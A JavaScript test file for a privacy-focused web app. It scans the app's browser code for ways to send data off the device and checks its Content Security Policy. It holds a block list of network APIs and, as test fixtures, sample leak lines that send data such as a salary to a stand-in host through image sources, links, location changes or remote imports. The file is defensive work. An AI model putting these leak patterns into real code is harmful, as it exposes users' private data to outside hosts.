// A static scan of the code the browser runs: nothing in js/ (except the generated data modules)
// or sw.js may contain a way to send data off the device. The Content Security Policy blocks most
// of these at run time (connect-src 'none'); this scan also covers the dedicated worker, which a
// <meta> policy does not reach, and keeps the code honest about what it could do.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readdir, readFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = resolve(fileURLToPath(new URL('../..', import.meta.url)));

// Tokens that may not appear at all (in code or comments).
const BANNED = [
  ['XMLHttpRequest', /XMLHttpRequest/],
  ['sendBeacon', /sendBeacon/],
  ['WebSocket', /WebSocket/],
  ['EventSource', /EventSource/],
  ['document.cookie', /document\s*\.\s*cookie/],
  ['indexedDB', /indexedDB/i],
  ['<form', /<form/i],
  ['window.open(', /(?:\bwindow\s*\.\s*|(?<![.\w$]))open\s*\(/],
  ['postMessage to another window', /\b(?:opener|parent|top)\s*\.\s*postMessage/],
];
// Only the service worker fetches (the site's own files, for the offline copy).
const SW_ONLY = [
  ['fetch(', /\bfetch\s*\(/],
  ['importScripts(', /\bimportScripts\s*\(/],
];
// Anything that navigates the page or points it somewhere: allowed only where listed below.
const NAVIGATION = [
  /\blocation\s*(?:\.\s*(?:href|hash|pathname|search|host|hostname|protocol|port|origin))?\s*=(?!=)/,
  /\blocation\s*\.\s*(?:assign|replace)\s*\(/,
  /\.\s*href\s*=(?!=)/,
  /\.\s*(?:src|action|formAction|ping)\s*=(?!=)/,
];
const ROUTE = `'#\\/[a-z]+'`;
// file -> lines (trimmed, exact shape) that may navigate. Only literal hash routes of this app.
export const NAVIGATION_ALLOWLIST = {
  'js/app/main.js': [new RegExp(`^location\\.replace\\(${ROUTE}\\);$`)],
  // Asks the browser to fetch the app's own modules early: paths from the list written into the
  // file by scripts/build-preloads.mjs (tests/app/preloads.test.mjs checks each is a file in js/).
  'js/boot.js': [/^link\.href = href;$/],
  'js/app/views/privacy.js': [new RegExp(`^location\\.replace\\(${ROUTE}\\);$`)],
  // Opening a saved or shared plan shows it: only the app's own plan route with a number.
  'js/app/views/share.js': [/^location\.hash = `#\/plan\/\$\{Number\(\w+\)\}`;$/],
  // Reserved: builds links to official services (Phase 9+); still under connect-src 'none'.
  'js/app/handoff/nav.js': [/.*/],
};

// Problems in one file's source: [{ line, rule, text }].
export function scan(file, source) {
  const problems = [];
  source.split(/\r?\n/).forEach((text, i) => {
    const line = i + 1;
    for (const [rule, re] of BANNED) if (re.test(text)) problems.push({ line, rule, text });
    if (file !== 'sw.js') for (const [rule, re] of SW_ONLY) if (re.test(text)) problems.push({ line, rule, text });
    if (NAVIGATION.some((re) => re.test(text)) && !(NAVIGATION_ALLOWLIST[file] ?? []).some((re) => re.test(text.trim()))) {
      problems.push({ line, rule: 'navigation outside the allowlist', text });
    }
    for (const [, spec] of text.matchAll(/\bimport\s*\(\s*([`'"][^`'"]*)/g)) {
      if (!/^[`'"]\.\.?\//.test(spec)) problems.push({ line, rule: 'import() of a non-relative module', text });
    }
  });
  return problems;
}

async function sources(dir) {
  const out = [];
  for (const entry of await readdir(join(ROOT, dir), { withFileTypes: true })) {
    const rel = `${dir}/${entry.name}`;
    if (rel === 'js/generated') continue;
    if (entry.isDirectory()) out.push(...await sources(rel));
    else if (/\.m?js$/.test(entry.name)) out.push(rel);
  }
  return out;
}

test('no code in js/ or sw.js can send data off the device', async () => {
  const files = [...await sources('js'), 'sw.js'];
  assert.ok(files.includes('js/app/main.js') && files.includes('js/app/optimizer.worker.js'));
  const problems = [];
  for (const file of files) {
    for (const p of scan(file, await readFile(join(ROOT, file), 'utf8'))) problems.push(`${file}:${p.line} ${p.rule}: ${p.text.trim()}`);
  }
  assert.deepEqual(problems, []);
});

test('only sw.js fetches, and only from the precache list', async () => {
  const sw = await readFile(join(ROOT, 'sw.js'), 'utf8');
  assert.match(sw, /importScripts\('js\/generated\/precache\.js'\)/);
  assert.match(sw, /url\.origin !== scope\.origin \|\| url\.search !== ''/);
  assert.match(sw, /request\.method !== 'GET'/);
});

test('the scanner catches what it should', () => {
  const rules = (file, src) => scan(file, src).map((p) => p.rule);
  assert.deepEqual(rules('js/app/x.js', "fetch('/api')"), ['fetch(']);
  assert.deepEqual(rules('sw.js', 'fetch(request)'), []);
  assert.deepEqual(rules('js/app/x.js', 'navigator.sendBeacon(u, d)'), ['sendBeacon']);
  assert.deepEqual(rules('js/app/x.js', "document.cookie = 'a=1'"), ['document.cookie']);
  assert.deepEqual(rules('js/app/x.js', "window.open('https://x.example')"), ['window.open(']);
  assert.deepEqual(rules('js/app/x.js', "open('https://x.example')"), ['window.open(']);
  assert.deepEqual(rules('sw.js', 'caches.open(CACHE)'), []);
  assert.deepEqual(rules('js/app/x.js', "img.src = 'https://x.example/p?' + salary"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/x.js', "a.href = 'https://x.example'"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/main.js', "location.href = 'https://x.example'"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/main.js', "location.replace('https://x.example/?' + data)"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/main.js', "    location.replace(state.done ? '#/plans' : '#/start');"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/main.js', "location.replace('#/planner');"), []);
  assert.deepEqual(rules('js/app/main.js', 'location.hash = route;'), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/views/share.js', '  location.hash = `#/plan/${Number(index)}`;'), []);
  assert.deepEqual(rules('js/app/views/share.js', 'location.hash = `#/plan/${index}`;'), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/views/share.js', "location.href = 'https://x.example/#' + data;"), ['navigation outside the allowlist']);
  assert.deepEqual(rules('js/app/x.js', "import('https://x.example/m.js')"), ['import() of a non-relative module']);
  assert.deepEqual(rules('js/app/x.js', 'if (location.hash === x) go();'), []);
});

test('index.html enforces connect-src none and the full policy', async () => {
  const html = await readFile(join(ROOT, 'index.html'), 'utf8');
  const policy = html.match(/http-equiv="Content-Security-Policy" content="([^"]+)"/)?.[1];
  assert.equal(policy, "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data: blob:; font-src 'self'; connect-src 'none'; worker-src 'self'; manifest-src 'self'; form-action 'none'; base-uri 'none'; object-src 'none'");
  assert.match(html, /<meta name="referrer" content="no-referrer">/);
});
